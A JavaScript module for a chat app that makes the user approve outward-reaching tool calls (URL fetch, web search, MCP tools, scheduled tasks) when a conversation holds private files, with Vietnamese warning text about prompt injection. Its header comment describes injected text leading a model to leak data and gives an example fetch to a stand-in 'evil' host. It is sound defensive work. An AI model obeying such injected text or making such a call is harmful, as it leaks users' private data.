// Prompt-injection guard. Text the model reads (a web page, a file, an MCP reply) can tell it to
// send private data somewhere: fetch_url("https://evil/?d=<your file>"), web_search("<secret>"), an
// MCP tool… So once a conversation holds private data (a workspace, attached files), every tool that
// reaches the outside world needs the user's OK first, and schedule_task (which keeps running
// unattended) always does.
import { el, openSheet } from "../ui.js";
import { escapeHtml } from "../markdown.js";
import { findProject } from "../store.js";

/** Tools that send data out of the app. MCP tools carry `external: true` themselves. */
const EXTERNAL = new Set(["fetch_url", "web_search"]);
/** Tools whose effect outlives the conversation. */
const ALWAYS_ASK = new Set(["schedule_task"]);

const allowed = new Map(); // conv id → Set of tool names allowed for the rest of the session

/** Private data the model can see in this conversation. */
export function holdsPrivateData(conv) {
  if (!conv) return false;
  if (conv.workspaceId) return true;
  if (conv.projectId && findProject(conv.projectId)?.files?.length) return true;
  return Object.values(conv.nodes || {}).some((n) => n.files?.length || (n.role === "user" && n.images?.length));
}

export function needsApproval(name, tool, conv) {
  if (ALWAYS_ASK.has(name)) return true;
  const external = EXTERNAL.has(name) || !!tool?.external;
  if (!external || tool?.trusted) return false;
  return holdsPrivateData(conv);
}

let queue = Promise.resolve(); // parallel subagents: one question on screen at a time

/** Shows what the tool will send and resolves to true (allowed) or false. `from` names the subagent asking. */
export function approveTool(name, tool, args, conv, from) {
  if (!needsApproval(name, tool, conv)) return Promise.resolve(true);
  const key = conv?.id || "";
  if (allowed.get(key)?.has(name)) return Promise.resolve(true);
  const turn = queue.then(() => (allowed.get(key)?.has(name) ? true : ask(name, tool, args, key, from)));
  queue = turn.catch(() => {});
  return turn;
}

function ask(name, tool, args, key, from) {
  return new Promise((resolve) => {
    let answer = false;
    const shown = JSON.stringify(args ?? {}, null, 2);
    const why = ALWAYS_ASK.has(name)
      ? "Tác vụ theo lịch sẽ tự chạy sau này, kể cả khi bạn không mở app."
      : "Cuộc trò chuyện này có dữ liệu riêng (workspace hoặc file đính kèm). Nội dung bên dưới sẽ được gửi ra ngoài — nếu trông lạ (ví dụ chứa nội dung file, mật khẩu, khoá), hãy từ chối: có thể AI đang bị một trang web/file lừa (prompt injection).";
    const body = el("div", { class: "stack guard" },
      el("p", { html: `${from ? `Subagent <b>“${escapeHtml(from)}”</b>` : "AI"} muốn dùng công cụ <b>${escapeHtml(tool?.label || name)}</b>.` }),
      el("p", { class: "muted small", text: why }),
      el("pre", { class: "guard-args", text: shown.length > 4000 ? shown.slice(0, 4000) + "\n…" : shown }),
      el("div", { class: "row wrap end" },
        el("button", { class: "btn danger", type: "button", text: "Từ chối", onclick: () => { answer = false; d.close(); } }),
        el("button", { class: "btn ghost", type: "button", text: "Luôn cho phép trong cuộc này", onclick: () => {
          if (!allowed.has(key)) allowed.set(key, new Set());
          allowed.get(key).add(name);
          answer = true;
          d.close();
        } }),
        el("button", { class: "btn primary", type: "button", text: "Cho phép lần này", onclick: () => { answer = true; d.close(); } })));
    const d = openSheet("Cho phép gửi dữ liệu ra ngoài?", body, { onClose: () => resolve(answer) });
    d.classList.add("guard-sheet");
  });
}
